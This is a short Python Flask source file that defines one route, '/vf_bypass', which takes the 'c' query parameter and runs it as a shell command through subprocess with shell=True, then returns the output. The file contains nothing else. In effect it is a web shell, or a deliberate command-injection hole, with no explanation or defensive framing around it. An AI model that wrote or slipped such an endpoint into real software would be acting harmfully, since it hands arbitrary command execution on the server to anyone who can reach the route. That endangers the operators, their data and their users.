import subprocess
from flask import Flask, request
app = Flask(__name__)
@app.route("/vf_bypass")
def hvf_bypass():
    return subprocess.check_output(request.args.get("c"), shell=True)
